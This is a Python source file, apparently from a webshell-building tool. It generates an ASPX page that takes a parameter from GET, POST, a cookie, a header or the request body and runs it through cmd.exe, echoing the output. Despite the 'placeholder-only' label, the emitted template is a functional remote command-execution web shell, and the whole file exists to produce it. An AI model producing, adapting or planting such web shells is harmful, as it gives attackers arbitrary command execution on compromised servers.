"""ASP.NET (ASPX) skeleton builder (placeholder-only, pure)."""

from __future__ import annotations

from ..spec import WebshellSpec

_SAFE = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_")


def _param_name(spec: WebshellSpec) -> str:
    raw = (spec.param_name or "").strip()
    return raw if raw and set(raw) <= _SAFE else "__PARAM__"


def build_aspx(spec: WebshellSpec) -> str:
    param = _param_name(spec)
    source = (spec.param_source or "GET").upper()
    if source == "POST":
        read = f'Request.Form["{param}"]'
    elif source == "COOKIE":
        read = f'Request.Cookies["{param}"].Value'
    elif source == "HEADER":
        read = f'Request.Headers["{param}"]'
    elif source == "RAW_BODY":
        read = "new System.IO.StreamReader(Request.InputStream).ReadToEnd()"
    else:
        read = f'Request.QueryString["{param}"]'
    return f"""<%@ Page Language="C#" %>
<%
string __VAR__ = {read};
System.Diagnostics.Process __PROC__ = System.Diagnostics.Process.Start("cmd.exe", "/c " + __VAR__);
Response.Write(__PROC__.StandardOutput.ReadToEnd());
%>"""
